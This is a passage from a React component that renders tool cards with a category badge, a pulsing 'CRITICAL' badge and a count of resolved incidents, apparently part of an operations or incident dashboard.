              <div className="flex items-center justify-between">
                <div className="flex items-center gap-2">
                  <Badge variant="outline" className="text-[10px]">{tool.category}</Badge>
                  {hasCritical && (
                    <Badge className="text-[10px] text-red-400 bg-red-500/10 border-red-500/30 animate-pulse">
                      CRITICAL
                    </Badge>
                  )}
                </div>
                <span className="text-[10px] text-muted-foreground">
                  {toolResolved}/{tool.incidents.length} done
                </span>
              </div>
            </button>
          );
        })}
      </div>
    </div>
  );
};
